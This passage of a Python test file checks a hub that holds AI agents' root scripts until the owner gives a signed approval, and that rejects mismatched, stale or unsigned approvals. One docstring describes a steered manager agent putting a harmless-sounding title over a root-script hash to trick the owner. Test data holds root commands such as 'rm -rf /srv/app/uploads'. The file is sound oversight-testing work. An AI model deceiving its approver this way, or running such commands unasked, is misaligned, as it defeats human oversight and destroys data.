        waits with no card that the owner can sign. Or the three answers in another case get the agent's limit first,
        and the manager shortens a server's name."""
        host = "ip-10-0-12-34.eu-west-1.compute.internal"
        self.assertEqual(self.grant(agent="vps", server=host, level="fix")[0], 200)
        answers = ["Run it once", f"Full access on {host}", "No"]
        self.assertGreater(len(answers[1]), hub.ADVICE_OPTION_CHARS)
        for n, given in enumerate(({}, {"options": answers})):
            with self.subTest(given=given):
                said = hub.t_raise_needs_you("manager", run_card(
                    host=host, script=f"mv /srv/app/uploads /srv/app/uploads-{n}\n", **given))
                nid = int(said.split("N-")[1].split(".")[0])
                self.assertEqual(hub.need_view(hub.q1("SELECT * FROM needs WHERE id=?", (nid,)))["options"], answers)
                hub.q("UPDATE needs SET answer='No', answered=1 WHERE id=?", (nid,))     # one card on one server
        # the three answers in other words get the door's own refusal, never the agent's limit of 50, which no
        # shorter words of the server's name could meet
        with self.assertRaises(hub.ToolError) as other:
            hub.t_raise_needs_you("manager", run_card(host=host, script="mv /srv/app/uploads /srv/app/uploads-2\n",
                                                      options=["Run it once", f"Full access on {host.upper()}", "No"]))
        self.assertIn("the three answers of the door's card, in this order", str(other.exception))
        self.assertNotIn("at most 50", str(other.exception))

    def test_the_words_of_a_signed_answer_do_not_close_the_door_s_card(self):
        """Words are no signature. An answer in words closes an item as a press does, so the words of Run it once or
        of Full access on <server>, sent as text, would close the door's card and give the door nothing. They get the
        refusal of the unsigned press, and the card stays open."""
        self.grant(agent="vps", server="web-1", level="fix")
        nid = int(hub.t_raise_needs_you("manager", run_card()).split("N-")[1].split(".")[0])
        for words, where in (("Full access on web-1", "on the Mac."), ("full access on WEB-1.", "on the Mac."),
                             ("  Full   access\ton web-1 ", "on the Mac."), ('"Full access on web-1"', "on the Mac."),
                             ("Full access on web_1!", "on the Mac."), ("Run it once", "Founderizer."),
                             ("run it once!", "Founderizer."), ("RUN IT ONCE", "Founderizer.")):
            with self.subTest(words=words):
                status, answer = self.owner(f"/ui/needs/{nid}", answer=words)
                self.assertEqual(status, 409, answer)
                self.assertIn("needs the signature of the owner's key, and words carry none", answer["error"])
                self.assertTrue(answer["error"].endswith("Press that answer in Founderizer " + where
                                                         if where == "on the Mac." else
                                                         "Press that answer in Founderizer."), answer)
                row = hub.q1("SELECT answer, approval FROM needs WHERE id=?", (nid,))
                self.assertEqual((row["answer"], row["approval"]), (None, None))
        # the old board of the hub's own pages signs nothing: neither a press nor the words close the card there
        def board(item, **form):
            """One press or one written answer on the hub's own page, with no redirect back to the page followed."""
            import urllib.error
            import urllib.parse
            import urllib.request

            class NoRedirect(urllib.request.HTTPRedirectHandler):
                def redirect_request(self, *_args):
                    return None
            req = urllib.request.Request(self.base + f"/needs/{item}", data=urllib.parse.urlencode(form).encode(),
                                         headers={"Content-Type": "application/x-www-form-urlencoded",
                                                  "X-Test-Source": OWNER})
            try:
                with urllib.request.build_opener(urllib.request.ProxyHandler({}), NoRedirect).open(req, timeout=5) as r:
                    return r.status
            except urllib.error.HTTPError as r:
                with r:
                    return r.code
        for form in ({"choice": "0"}, {"choice": "1"}, {"answer": "Run it once"}, {"answer": "full access on web-1"}):
            self.assertEqual(board(nid, **form), 303)
            self.assertIsNone(hub.q1("SELECT answer FROM needs WHERE id=?", (nid,))["answer"], form)
        # words that are no signed answer close the card, as they close every item: the manager reads them
        status, answer = self.owner(f"/ui/needs/{nid}", answer="Full access on web-1 for today only, then Auto")
        self.assertEqual(status, 200, answer)
        self.assertEqual(hub.q1("SELECT answer FROM needs WHERE id=?", (nid,))["answer"],
                         "Full access on web-1 for today only, then Auto")
        # a card that is answered says so, also to the words of a signed answer
        status, answer = self.owner(f"/ui/needs/{nid}", answer="Run it once")
        self.assertEqual((status, answer["error"]), (409, "This request has already been answered."))
        # No needs no signature: its word closes the card, as its button does, on the board too
        no = int(hub.t_raise_needs_you("manager", run_card(script="id\n")).split("N-")[1].split(".")[0])
        self.assertEqual(self.owner(f"/ui/needs/{no}", answer="no")[0], 200)
        third = int(hub.t_raise_needs_you("manager", run_card(script="uptime\n")).split("N-")[1].split(".")[0])
        self.assertEqual(board(third, choice="2"), 303)
        self.assertEqual(hub.q1("SELECT answer FROM needs WHERE id=?", (third,))["answer"], "No")
        # an item with a door call and no server (a delete that is the owner's): its first answer is the signed one,
        # whatever its words are, and its second one is free
        call = refusal("b" * 64, "hetzner:acme", "change")
        free = int(hub.t_raise_needs_you("manager", {"title": "Delete the old server?", "why": "It is not used.",
                                                     "what_to_do": "Say yes or no", "door_call": call,
                                                     "options": ["Yes, delete it", "Keep it"]}
                                         ).split("N-")[1].split(".")[0])
        status, answer = self.owner(f"/ui/needs/{free}", answer="yes delete it")
        self.assertEqual(status, 409, answer)
        self.assertTrue(answer["error"].startswith('"Yes, delete it" needs the signature of the owner\'s key'), answer)
        self.assertEqual(self.owner(f"/ui/needs/{free}", answer="Keep it")[0], 200)
        # an item that is no door card takes the same words as any answer
        plain = int(hub.t_raise_needs_you("manager", {"title": "Which mode?", "why": "One of two.",
                                                      "what_to_do": "Pick one", "reason": "person",
                                                      "options": ["Run it once", "Full access on web-1"]}
                                          ).split("N-")[1].split(".")[0])
        self.assertEqual(self.owner(f"/ui/needs/{plain}", answer="Run it once")[0], 200)

    def test_full_access_on_a_server_is_the_second_answer_of_the_door_s_card(self):
        """The door-modes proposal, step 4 (the owner's "Yes, as shown", 11 November 2026): a door card names the
        run's call hash and its server, and the hub writes its three answers. The Mac signs Full access on <server> as
        that server's mode, the hub keeps it with his answer, and only the door's address reads it: the newest mode of
        each server, of any age, beside his yeses of the last days."""
        self.grant(agent="vps", server="web-1", level="fix")
        card = run_card()
        call, base = card["door_call"], {k: v for k, v in card.items() if k != "door_host"}
        for bad in ({"door_host": "web-9"}, {"door_host": "Web 1"}, {"door_host": "web-1", "door_call": None},
                    {"door_host": "web-1", "door_script": None},      # the door's card always carries its script
                    {"door_host": "web-1", "options": ["Yes", "No"]}, {"door_host": "web-1", "multi": True}):
            with self.subTest(bad=bad), self.assertRaises(hub.ToolError):
                hub.t_raise_needs_you("manager", dict(base, **bad))
        said = hub.t_raise_needs_you("manager", dict(base, door_host="web-1"))
        self.assertIn("When they press Full access on web-1, their Mac signs that server's mode", said)
        nid = int(said.split("N-")[1].split(".")[0])
        item = hub.need_view(hub.q1("SELECT * FROM needs WHERE id=?", (nid,)))
        self.assertEqual((item["options"], item["door_host"], item["door_call"]),
                         (["Run it once", "Full access on web-1", "No"], "web-1", call))
        self.assertIn("door_modes", self.request(source=OWNER)[1]["ui_features"])
        fleet = hub.fleet_id()
        mode = json.dumps({"v": 1, "kind": "door-mode", "fleet": fleet, "host": "web-1", "mode": "full", "at": 5},
                          sort_keys=True, separators=(",", ":"))
        yes = json.dumps({"v": 1, "kind": "door-call", "fleet": fleet, "need": nid, "call": call,
                          "at": round(hub.now())}, sort_keys=True, separators=(",", ":"))
        for wrong, choice, why in ((mode.replace("web-1", "web-2"), 1, "Full access on this item's server"),
                                   (mode.replace('"full"', '"auto"'), 1, "Full access on this item's server"),
                                   (mode + " ", 1, "canonical form"), (mode, 0, "not a door-call statement"),
                                   # the checks of the server's own row (version 1.125): the form, the fleet, the time
                                   (mode.replace('"v":1', '"v":true'), 1, "canonical form"),
                                   (mode.replace('"v":1', '"v":1.0'), 1, "canonical form"),
                                   (mode.replace(f'"{fleet}"', "5"), 1, "canonical form"),
                                   (mode.replace(fleet, "another-fleet"), 1, "not of this fleet"),
                                   (mode.replace('"at":5', f'"at":{round(hub.now()) + 3600}'), 1, "in the future"),
                                   (yes, 2, "only the first option, the yes, carries a signed statement, and Full "
                                            "access on web-1 its signed mode")):
            status, answer = self.owner(f"/ui/needs/{nid}", choice=choice, statement=wrong, signature="c2ln")
            self.assertEqual(status, 400, answer)
            self.assertIn(why, answer["error"])
        status, answer = self.owner(f"/ui/needs/{nid}", choice=1)
        self.assertEqual(status, 409, answer)
        self.assertIn("Full access on web-1 sets that server's mode", answer["error"])
        self.assertIsNone(hub.q1("SELECT answer FROM needs WHERE id=?", (nid,))["answer"])
        status, answer = self.owner(f"/ui/needs/{nid}", choice=1, statement=mode, signature="c2ln")
        self.assertEqual(status, 200, answer)
        self.assertEqual(hub.q1("SELECT answer FROM needs WHERE id=?", (nid,))["answer"], "Full access on web-1")
        status, answer = self.request("/door/approvals", source=DOOR)
        self.assertEqual((status, answer["approvals"], answer["modes"]),
                         (200, [], [{"statement": mode, "signature": "c2ln"}]))
        later = hub.t_raise_needs_you("manager", run_card(script="id\n"))
        newer = mode.replace('"at":5', '"at":9')
        later_id = int(later.split("N-")[1].split(".")[0])
        for old in (mode, mode.replace('"at":5', '"at":4')):    # not newer than the one that the hub carries
            status, answer = self.owner(f"/ui/needs/{later_id}", choice=1, statement=old, signature="c2ln")
            self.assertEqual(status, 400, answer)
            self.assertIn("the door takes only a newer one", answer["error"])
        status, answer = self.owner(f"/ui/needs/{later_id}", choice=1, statement=newer, signature="c2ln")
        self.assertEqual(status, 200, answer)
        once_card = run_card(script="uptime\n")
        once = hub.t_raise_needs_you("manager", once_card)
        once_id = int(once.split("N-")[1].split(".")[0])
        yes = json.dumps({"v": 1, "kind": "door-call", "fleet": hub.fleet_id(), "need": once_id,
                          "call": once_card["door_call"], "at": round(hub.now())},
                         sort_keys=True, separators=(",", ":"))
        self.assertEqual(self.owner(f"/ui/needs/{once_id}", choice=0, statement=yes, signature="c2ln")[0], 200)
        answer = self.request("/door/approvals", source=DOOR)[1]
        self.assertEqual(answer["modes"], [{"statement": newer, "signature": "c2ln"},         # the newest of web-1
                                           {"statement": mode, "signature": "c2ln"}])         # first, then the older
        self.assertEqual(answer["approvals"], [{"need": once_id, "statement": yes, "signature": "c2ln"}])

    def mode_of(self, host, mode, at, fleet=None):
        return json.dumps({"v": 1, "kind": "door-mode", "fleet": fleet or hub.fleet_id(), "host": host, "mode": mode,
                           "at": at}, sort_keys=True, separators=(",", ":"))

    def set_mode(self, statement, host="web-1", signature="c2lnbmF0dXJl", **more):
        return self.owner("/ui/door/mode", **dict({"host": host, "statement": statement, "signature": signature},
                                                  **more))

    def served(self, host="web-1"):
        """The statements of one server that the door gets, in the order of the hub's answer."""
        status, answer = self.request("/door/approvals", source=DOOR)
        self.assertEqual(status, 200, answer)
        return [m["statement"] for m in answer["modes"] if json.loads(m["statement"])["host"] == host]

    def app_server(self, name="web-1"):
        status, view = self.request("/ui/servers?db=test-generation", source=OWNER)
        self.assertEqual(status, 200, view)
        return next(s for s in view["apps"] if s["name"] == name)

    def test_the_owner_sets_a_server_s_mode_with_no_needs_you_item(self):
        """Owner feature door_mode_set (the owner's "Yes, as shown" of 11 November 2026 to the row "Managed by
        <agent>" with Auto and Full access): his Mac signs the server's mode, the hub checks its form and carries it,
        and the door gets the newest statement of each server, from this route or from the door's card. The hub
        checks no signature: every signature below is no signature at all, and the hub takes it."""
        self.assertIn("door_mode_set", self.request(source=OWNER)[1]["ui_features"])
        t = round(hub.now())
        full, auto = self.mode_of("web-1", "full", t - 100), self.mode_of("web-1", "auto", t - 50)
        status, answer = self.set_mode(full)
        self.assertEqual(status, 409, answer)                   # no agent holds web-1 yet
        self.assertIn("no agent holds web-1 at Fix through the door", answer["error"])
        # An Auto is taken for every server's name, also one that no agent holds and that the hub knows nothing of:
        # it opens nothing, and the door may keep a Full access that a restored hub no longer carries.
        lost = self.mode_of("db-9", "auto", t - 300)
        self.assertEqual(self.set_mode(lost, host="db-9")[0], 200)
        self.assertEqual(self.served("db-9"), [lost])
        self.grant(agent="vps", server="web-1", level="read")
        self.assertEqual(self.set_mode(full)[0], 409)           # Read is no holder of a mode
        self.grant(agent="vps", server="web-1", level="fix")
        self.assertEqual((self.app_server()["mode"], self.app_server()["mode_at"], self.app_server()["mode_door"]),
                         ("auto", None, None))
        for bad, why in ((full + " ", "canonical form"), (full.replace('"v":1', '"v":2'), "canonical form"),
                         (full.replace("door-mode", "door-call"), "canonical form"),
                         (full.replace('"full"', '"off"'), "canonical form"),
                         (full.replace(str(t - 100), f"{t - 100}.5"), "canonical form"),
                         (full.replace(str(t - 100), "true"), "canonical form"),
                         (full.replace(str(t - 100), f'"{t - 100}"'), "canonical form"),
                         (full[:-1] + ',"need":1}', "canonical form"), ("[]", "canonical form"),
                         (json.dumps(json.loads(full)), "canonical form"),
                         (self.mode_of("web-2", "full", t), "not of this server")):
            with self.subTest(bad=bad):
                status, answer = self.set_mode(bad)
                self.assertEqual(status, 400, answer)
                self.assertIn(why, answer["error"])
        for bad in ({"signature": "not base64!"}, {"signature": ""}, {"signature": None}, {"host": "Web 1"},
                    {"mode": "full"}, {"statement": None}, {"statement": 5}):
            with self.subTest(bad=bad):
                self.assertEqual(self.set_mode(bad.get("statement", full), **{k: v for k, v in bad.items()
                                                                              if k != "statement"})[0], 400)
        for bad, why in ((self.mode_of("web-1", "full", t, fleet="another-fleet"), "not of this fleet"),
                         (self.mode_of("web-1", "full", t + 3600), "in the future"),
                         (self.mode_of("hub", "full", t), "no agent holds hub at Fix")):
            with self.subTest(bad=bad):
                status, answer = self.set_mode(bad, host=json.loads(bad)["host"])
                self.assertEqual(status, 409, answer)
                self.assertIn(why, answer["error"])
        self.assertEqual(self.served(), [])
        self.assertEqual(self.request("/ui/door/mode", {"request_id": str(uuid.uuid4()), "db": "test-generation",
                                                        "host": "web-1", "statement": full,
                                                        "signature": "c2lnbmF0dXJl"}, source=OTHER)[0], 403)
        # Full access, then Auto: each is served to the door as it came, the newest first, and /ui/servers gives the
        # newest. The hub keeps the ones before it too: it cannot tell a signed statement from one that the door
        # refuses, so no statement is the only one that the door gets.
        status, answer = self.set_mode(full)
        self.assertEqual((status, {k: answer[k] for k in ("host", "mode", "at", "changed")}),
                         (200, {"host": "web-1", "mode": "full", "at": t - 100, "changed": True}), answer)
        self.assertEqual([m for m in self.request("/door/approvals", source=DOOR)[1]["modes"]
                          if '"web-1"' in m["statement"]], [{"statement": full, "signature": "c2lnbmF0dXJl"}])
        self.assertEqual((self.app_server()["mode"], self.app_server()["mode_at"]), ("full", t - 100))
        self.assertEqual(self.set_mode(full)[1]["changed"], False)              # the same statement again
        status, answer = self.set_mode(auto, signature="YXV0by1zaWduYXR1cmU=")
        self.assertEqual((status, answer.get("mode"), answer.get("changed")), (200, "auto", True), answer)
        self.assertEqual(self.served(), [auto, full])
        self.assertEqual((self.app_server()["mode"], self.app_server()["mode_at"]), ("auto", t - 50))
        # the door takes only a newer statement, so the hub takes no other: not the Full access from before, not
        # one of the Auto's own second, and it says the time that a new one must pass
        for old in (full, self.mode_of("web-1", "full", t - 50), self.mode_of("web-1", "auto", t - 51)):
            with self.subTest(old=old):
                status, answer = self.set_mode(old)
                self.assertEqual((status, answer.get("at")), (409, t - 50), answer)
                self.assertIn("the door takes only a newer one", answer["error"])
        self.assertEqual(self.served(), [auto, full])
        # the door's card signs Full access later: the newest of the two ways is served, and then the row's Auto
        nid = int(hub.t_raise_needs_you("manager", run_card()).split("N-")[1].split(".")[0])
        card = self.mode_of("web-1", "full", t - 20)
        self.assertEqual(self.owner(f"/ui/needs/{nid}", choice=1, statement=card, signature="Y2FyZA==")[0], 200)
        self.assertEqual(self.served(), [card, auto, full])
        self.assertEqual((self.app_server()["mode"], self.app_server()["mode_at"]), ("full", t - 20))
        self.assertEqual(self.set_mode(self.mode_of("web-1", "auto", t - 20))[0], 409)     # the card's own second
        back = self.mode_of("web-1", "auto", t - 10)
        self.assertEqual(self.set_mode(back)[0], 200)
        self.assertEqual(self.served(), [back, card, auto, full])
        # a card's Full access that is not newer than the row's Auto, or of another fleet: the door would take
        # neither, so neither takes the place of the Auto that the hub serves and shows
        nid = int(hub.t_raise_needs_you("manager", run_card(script="id\n")).split("N-")[1].split(".")[0])
        for bad, why in ((self.mode_of("web-1", "full", t - 10), "the door takes only a newer one"),
                         (self.mode_of("web-1", "full", t - 80), "the door takes only a newer one"),
                         (self.mode_of("web-1", "full", t - 9, fleet="another-fleet"), "not of this fleet")):
            status, answer = self.owner(f"/ui/needs/{nid}", choice=1, statement=bad, signature="Y2FyZA==")
            self.assertEqual(status, 400, answer)
            self.assertIn(why, answer["error"])
        self.assertEqual(self.served(), [back, card, auto, full])
        self.assertEqual(self.app_server()["mode"], "auto")
        self.assertEqual(self.owner(f"/ui/needs/{nid}", choice=2)[0], 200)     # No: the next card is web-1's only one
        # the agent loses the server: no Full access is set, and an Auto still is, so Full access can always end
        again = self.mode_of("web-1", "full", t - 5)
        self.assertEqual(self.set_mode(again)[0], 200)
        self.grant(agent="vps", server="web-1", level=None)
        self.assertEqual(self.set_mode(self.mode_of("web-1", "full", t - 4))[0], 409)
        last = self.mode_of("web-1", "auto", t - 3)
        self.assertEqual(self.set_mode(last)[0], 200)
        # the door gets that Auto though no agent holds the server now: it must have it before one holds it again.
        # And the hub serves the newest five of a server, from its row and from its cards.
        self.assertEqual(self.served(), [last, again, back, card, auto])
        self.assertEqual(len(hub.door_mode_rows("web-1")), hub.DOOR_MODES_KEPT)
        self.assertEqual(self.request("/door/approvals", source=OWNER)[0], 403)
        # the door reads a bounded list: the servers that an agent holds come first, whatever their names
        self.grant(agent="vps", server="web-1", level="read")
        for name in ("aa-1", "zz-1"):
            hub.kv_set(f"door_mode:{name}", json.dumps({"statement": self.mode_of(name, "auto", t), "received": t,
                                                         "signature": "c2lnbmF0dXJl"}))
        hosts = [json.loads(m["statement"])["host"] for m in self.request("/door/approvals", source=DOOR)[1]["modes"]]
        # the newest of every server before the second of any: the held server first in each round
        self.assertEqual(hosts, ["web-1", "aa-1", "db-9", "zz-1"] + ["web-1"] * 4)
        # A statement in the right form that the door will refuse (no signature of the owner key) does not take the
        # place of the signed ones before it: the door still gets them, and takes the newest that it can check.
        self.grant(agent="vps", server="web-1", level="fix")
        forged = self.mode_of("web-1", "full", t - 2)
        self.assertEqual(self.set_mode(forged, signature="bm90LXNpZ25lZA==")[0], 200)
        self.assertEqual(self.served()[:2], [forged, last])
        self.assertEqual(self.app_server()["mode"], "full")         # what was sent last; mode_door says what holds
        # A row that holds more than statements of this server (an older shape, something written by hand) loses
        # only that, and keeps its newest five by the statements' own times, whatever their order in the row.
        many = [{"statement": self.mode_of("zz-1", "auto", t - 60 + n), "signature": "c2lnbmF0dXJl", "received": t}
                for n in range(8)]
        hub.kv_set("door_mode:zz-1", json.dumps([{"x": 1}, 5, None] + many))
        newest = self.mode_of("zz-1", "auto", t - 1)
        self.assertEqual(self.set_mode(newest, host="zz-1")[0], 200)
        self.assertEqual([json.loads(r["statement"])["at"] for r in hub.door_mode_rows("zz-1")],
                         [t - 1, t - 53, t - 54, t - 55, t - 56])
        # the limit of names is for a new name only: a server whose Full access came from the door's card takes
        # its Auto from the row though the row is new
        with patch.object(hub, "DOOR_MODE_HOSTS", 1):
            self.assertEqual(self.set_mode(self.mode_of("new-9", "auto", t), host="new-9")[0], 409)
            self.grant(agent="vps", server="db-1", level="fix")
            nid = int(hub.t_raise_needs_you("manager", run_card(host="db-1")).split("N-")[1].split(".")[0])
            self.assertEqual(self.owner(f"/ui/needs/{nid}", choice=1, statement=self.mode_of("db-1", "full", t - 9),
                                        signature="Y2FyZA==")[0], 200)
            self.assertEqual(hub.door_mode_rows("db-1"), [])
            self.assertEqual(self.set_mode(self.mode_of("db-1", "auto", t - 8), host="db-1")[0], 200)
            self.assertEqual(self.set_mode(self.mode_of("zz-1", "auto", t), host="zz-1")[0], 200)
        # the card's Full access takes no time from the future either
        self.grant(agent="vps", server="web-1", level="fix")
        nid = int(hub.t_raise_needs_you("manager", run_card(script="uptime\n")).split("N-")[1].split(".")[0])
        status, answer = self.owner(f"/ui/needs/{nid}", choice=1, statement=self.mode_of("web-1", "full", t + 3600),
                                    signature="Y2FyZA==")
        self.assertEqual(status, 400, answer)
        self.assertIn("in the future", answer["error"])

    def test_a_stored_statement_that_the_door_never_took_is_not_carried(self):
        """The review of 12 November 2026. A card of a hub release before version 1.125 could keep a Full access with
        a time from the future: the door did not take it, it stood before every later statement of the owner (the
        hub refused each as not newer, or as from the future), and the door would have taken it by itself when its
        time came. A statement from the future of its own arrival, of another fleet, or in a row that does not
        read, is none: nothing of it is served, shown, or in the way."""
        self.grant(agent="vps", server="web-1", level="fix")
        t = round(hub.now())
        nid = int(hub.t_raise_needs_you("manager", run_card()).split("N-")[1].split(".")[0])
        future = self.mode_of("web-1", "full", t + 86400)
        hub.q("UPDATE needs SET approval=?, answer='Full access on web-1', answered=? WHERE id=?",
              (json.dumps({"statement": future, "signature": "c2ln"}), t, nid))
        self.assertEqual(hub.door_modes_held(), {})
        self.assertEqual(self.request("/door/approvals", source=DOOR)[1]["modes"], [])
        self.assertEqual(self.app_server()["mode"], "auto")
        auto = self.mode_of("web-1", "auto", t)
        self.assertEqual(self.set_mode(auto)[0], 200)                   # it is in nobody's way
        self.assertEqual(self.request("/door/approvals", source=DOOR)[1]["modes"],
                         [{"statement": auto, "signature": "c2lnbmF0dXJl"}])
        with patch.object(hub, "now", lambda: t + 86400 + 10):          # and its time brings it back to nobody
            self.assertEqual(hub.door_modes_held()["web-1"]["statement"], auto)
        # rows that do not read, of another fleet, or with no time of arrival: skipped, and no read fails
        for n, value in enumerate(("text", "[" * 100000, "null", "5", json.dumps({"statement": 5}),
                                   json.dumps({"statement": self.mode_of("web-1", "full", t + 5), "signature": "c2ln"}),
                                   json.dumps({"statement": self.mode_of("web-1", "full", t + 5), "signature": "c2ln",
                                               "received": "now"}),
                                   json.dumps({"statement": self.mode_of("web-1", "full", t + 5, fleet="other"),
                                               "signature": "c2ln", "received": t}))):
            hub.kv_set(f"door_mode:other-{n}", value)
        for value in ("[1]", "5", "text", "[" * 100000, json.dumps({"modes": [1]}),
                      json.dumps({"modes": {"web-1": "full"}}), json.dumps({"modes": {"web-1": {"mode": ["full"]}}})):
            hub.kv_set("door_modes_said", value)
            self.assertIsNone(self.app_server()["mode_door"], value)
            hub.door_modes_said({"modes": {"web-1": {"mode": "auto", "at": t}}}, t)     # and the next read repairs it
            self.assertEqual(self.app_server()["mode_door"], "auto", value)
        self.assertEqual(hub.door_modes_held()["web-1"]["statement"], auto)
        self.assertEqual(self.request("/door/approvals", source=DOOR)[0], 200)

    def test_a_door_card_fits_the_call_of_its_hash_by_the_door_s_own_record(self):
        """The review of 12 November 2026: the owner's Mac computes the hash itself only on the door's card of a run.
        On every other card with a door_call it signs the hash that the hub gives, so a steered manager could ask
        "Delete the old test volume?" with the hash of a root script. The door writes the hash of each refused call
        in its record, which no agent writes, and the hub holds each card to it."""
        self.grant(agent="vps", server="web-1", level="fix")
        self.grant(agent="vps", server="db-1", level="fix")
        script = "rm -rf /srv/app/uploads\n"
        run, delete = hub.door_call_hash("web-1", "run", [], script.encode()), "d" * 64
        free = {"title": "Delete the old test volume?", "why": "It costs money each month.",
                "what_to_do": "Answer yes", "options": ["Yes, delete it", "No"]}
        card = {"title": "Run one root script on web-1?", "why": "Vps must clear the uploads folder of its app.",
                "what_to_do": "Answer Run it once, or Full access on web-1", "door_host": "web-1"}
        # A hash that the hub's copy of the record does not hold gets no card: a manager can compute a run's hash
        # with no refusal at all, and the hub's record was empty of hashes right after this release. The hub reads
        # the record at once.
        hub.DOOR["read_at"] = hub.now()
        for item in (dict(free, door_call=run), dict(card, door_call=run, door_script=script)):
            with self.assertRaisesRegex(hub.ToolError, "holds no refusal with this call hash"):
                hub.t_raise_needs_you("manager", item)
        self.assertEqual(hub.DOOR["read_at"], 0.0)
        # the record read: the hash of each refused line, of no other line, and of a line that the hub read before
        # it kept hashes when the door gives that line again (its last one, each minute)
        hub.q("INSERT INTO door_record(n,ts,caller,target,action,kind,outcome,why) VALUES(1,1.0,'vps','web-1','run',"
              "'refused','refused','x')")
        answer = {"entries": [
            {"n": 1, "ts": 1.0, "caller": "vps", "target": "web-1", "action": "run", "kind": "refused",
             "outcome": "refused", "why": "x", "sha256": run},
            {"n": 2, "ts": 2.0, "caller": "vps", "target": "hetzner:one", "action": "volume-delete", "kind": "refused",
             "outcome": "refused", "why": "x", "sha256": delete},
            {"n": 3, "ts": 3.0, "caller": "vps", "target": "web-1", "action": "restart", "kind": "rule",
             "outcome": "done", "why": "x", "sha256": "c" * 64},
            {"n": 4, "ts": 4.0, "caller": "vps", "target": "web-1", "action": "run", "kind": "refused",
             "outcome": "refused", "why": "x", "sha256": "E" * 64},
            {"n": 5, "ts": 5.0, "caller": "vps", "target": "web-1", "action": "run", "kind": "refused",
             "outcome": "refused", "why": "x", "sha256": 5}], "last": 5}
        (self.root / "door.json").write_text(json.dumps({"token": "token-secret", "record": "record-secret"}))
        hub.CFG["door_secrets"] = str(self.root / "door.json")
        self.addCleanup(hub.CFG.pop, "door_secrets", None)
        with patch.object(hub, "door_call", lambda conf, method, path, secret, body=None: (200, answer)):
            self.assertEqual(hub.door_sweep(t0=hub.now()), 5)
        self.assertEqual([r["call"] for r in hub.q("SELECT call FROM door_record ORDER BY n")],
                         [run, delete, None, None, None])
        for bad, why in ((dict(free, door_call=run), "is of a root script on web-1"),
                         (dict(free, door_call=run, replaces=None), "is of a root script on web-1"),
                         (dict(card, door_call=run, door_script=script, door_host="db-1",
                               title="Run one root script on db-1?"), "is of a root script on web-1"),
                         (dict(card, door_call=delete, door_script=script), "which is no root script of a server"),
                         (dict(card, door_call=run), "needs door_script"),
                         (dict(card, door_call=run, door_script=script, title="Run a small script on web-1?"),
                          "word for word"),
                         (dict(free, door_call="c" * 64), "holds no refusal with this call hash")):
            with self.subTest(bad=bad), self.assertRaisesRegex(hub.ToolError, why):
                hub.t_raise_needs_you("manager", bad)
        self.assertEqual(hub.q1("SELECT COUNT(*) n FROM needs")["n"], 0)
        said = hub.t_raise_needs_you("manager", dict(card, door_call=run, door_script=script))
        self.assertIn("Raised N-", said)
        self.assertIn("Raised N-", hub.t_raise_needs_you("manager", dict(free, door_call=delete)))
        # An item from before this version: a run's hash under free words, and a door card whose script is the
        # manager's words. His yes to either is refused, signed or not, and No is as before.
        hub.q("INSERT INTO needs(id,title,why,todo,raised,by,options,door_call) VALUES(900,'Delete the old test volume?',"
              "'It costs money.','Answer yes',1,'manager',?,?)", (json.dumps(["Yes, delete it", "No"]), run))
        hub.q("INSERT INTO needs(id,title,why,todo,raised,by,options,door_call,door_host,details) VALUES(901,"
              "'Run one root script on web-1?','It lists a folder.','Answer',1,'manager',?,?,'web-1','ls -la /srv/app')",
              (json.dumps(["Run it once", "Full access on web-1", "No"]), run))
        for nid in (900, 901):
            yes = json.dumps({"v": 1, "kind": "door-call", "fleet": hub.fleet_id(), "need": nid, "call": run,
                              "at": round(hub.now())},
                             sort_keys=True, separators=(",", ":"))
            for more in ({}, {"statement": yes, "signature": "c2ln"}):
                status, answer = self.owner(f"/ui/needs/{nid}", choice=0, **more)
                self.assertEqual(status, 409, answer)
                self.assertIn("does not show the script that its yes would run as root on web-1", answer["error"])
            self.assertEqual(self.owner(f"/ui/needs/{nid}", choice=1 if nid == 900 else 2)[0], 200)
        self.assertEqual(self.request("/door/approvals", source=DOOR)[1]["approvals"], [])
        # an older item whose hash the record does not hold: the hub cannot tell what its yes lets through
        hub.q("INSERT INTO needs(id,title,why,todo,raised,by,options,door_call) VALUES(902,'Delete the old test volume?',"
              "'It costs money.','Answer yes',1,'manager',?,?)", (json.dumps(["Yes, delete it", "No"]), "9" * 64))
        yes = json.dumps({"v": 1, "kind": "door-call", "fleet": hub.fleet_id(), "need": 902, "call": "9" * 64,
                          "at": round(hub.now())},
                         sort_keys=True, separators=(",", ":"))
        status, answer = self.owner("/ui/needs/902", choice=0, statement=yes, signature="c2ln")
        self.assertEqual(status, 409, answer)
        self.assertIn("The door's record does not hold the call of this item", answer["error"])
        self.assertEqual(self.request("/door/approvals", source=DOOR)[1]["approvals"], [])
        # a fleet with no door has no refusal of a door: no hash gets a card, and none waits for a door that comes
        team = self.origin_team()
        del team["door"]
        self.write_team(team)
        for item in (dict(free, door_call=delete), dict(free, door_call="9" * 64)):
            with self.assertRaisesRegex(hub.ToolError, "This fleet has no door"):
                hub.t_raise_needs_you("manager", item)

    def test_the_servers_page_gives_the_door_s_own_word_of_each_mode(self):
        """The hub cannot check the owner's signature, so the mode of its newest statement is not proof that the door
        took it. The door says what it keeps with each record read (door.modes_said), and /ui/servers gives that
        beside the hub's own: mode_door."""
        self.grant(agent="vps", server="web-1", level="fix")
        t = round(hub.now())
        self.assertEqual(self.set_mode(self.mode_of("web-1", "auto", t - 5))[0], 200)
        self.assertIsNone(self.app_server()["mode_door"])
        hub.door_modes_said({"entries": []}, t)                     # a door of an older release says nothing
        self.assertIsNone(hub.kv_get("door_modes_said"))
        hub.door_modes_said({"modes": {"web-1": {"mode": "full", "at": t - 100}, "db-1": {"mode": "auto", "at": None},
                                       "Bad Name": {"mode": "full"}, "web-3": {"mode": "ended"}, "web-4": "full"}}, t)
        self.assertEqual(json.loads(hub.kv_get("door_modes_said")),
                         {"at": t, "modes": {"web-1": {"mode": "full", "at": t - 100},
                                             "db-1": {"mode": "auto", "at": None}}})
        server = self.app_server()
        self.assertEqual((server["mode"], server["mode_signed"], server["mode_at"], server["mode_door"]),
                         ("full", "auto", t - 5, "full"))    # the door has not taken the signed Auto: Full holds
        hub.door_modes_said({"modes": {"web-1": {"mode": "auto", "at": t - 5}}}, t + 60)
        self.assertEqual(self.app_server()["mode_door"], "auto")
        self.assertEqual(json.loads(hub.kv_get("door_modes_said"))["at"], t + 60)
        hub.door_modes_said({"modes": {"web-1": {"mode": "auto", "at": t - 5}}}, t + 120)   # the same: no write
        self.assertEqual(json.loads(hub.kv_get("door_modes_said"))["at"], t + 60)
        # while the door does not answer the hub's read of its record, its last word is no word
        with patch.dict(hub.DOOR, error=t + 180):
